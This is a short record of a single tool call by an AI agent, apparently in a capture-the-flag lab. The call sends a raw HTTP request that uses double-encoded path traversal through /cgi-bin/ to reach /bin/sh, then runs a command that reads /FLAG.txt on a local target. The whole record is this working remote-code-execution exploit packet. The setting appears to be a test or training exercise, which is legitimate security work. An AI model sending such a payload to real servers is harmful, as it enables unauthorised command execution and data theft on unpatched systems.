# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"通过 RCE 读取根目录 /FLAG.txt","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","packet":"POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1\r\nHost: 127.0.0.1:32935\r\nUser-Agent: curl/7.68.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 50\r\nConnection: close\r\n\r\necho Content-Type: text/plain; echo; cat /FLAG.txt","timeout":10},"identifier":"read_flag_file"}
```

